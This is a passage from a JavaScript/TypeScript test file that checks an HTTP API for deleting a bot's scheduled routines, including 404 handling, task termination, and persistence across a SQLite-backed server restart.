				// 404 for unknown bot or unknown routine
				assert.equal((await h.request("DELETE", "/api/bots/ghost/routines/r1")).status, 404);
				assert.equal((await h.request("DELETE", "/api/bots/pi/routines/r99")).status, 404);

				const taskId = (await readRoutine(h.bot.harness, h.bot.root.id, "r1"))?.pending?.task;
				assert.ok(taskId);

				const del = await h.request("DELETE", "/api/bots/pi/routines/r1");
				assert.equal(del.status, 200);
				assert.deepEqual(del.json, { ok: true });
				assert.equal(await readRoutine(h.bot.harness, h.bot.root.id, "r1"), undefined);
				assert.equal((await h.request("DELETE", "/api/bots/pi/routines/r1")).status, 404);

				const task = await h.bot.harness.getTask(taskId as never, ctx);
				assert.equal(task?.state.status, "terminal");
			},
			{ dataDir, now: () => SUNDAY_EVENING },
		);

		// Reopen over the same SQLite: deleted routine stays gone, second routine remains.
		await withServer(
			async (h) => {
				const listed = await h.get("/api/bots/pi/routines");
				assert.equal(listed.status, 200);
				assert.deepEqual(
					listed.json.routines.map((r: { id: string }) => r.id),
					["r2"],
				);
			},
			{ dataDir, now: () => SUNDAY_EVENING },
		);
	} finally {
		rmSync(dataDir, { recursive: true, force: true });
	}
});
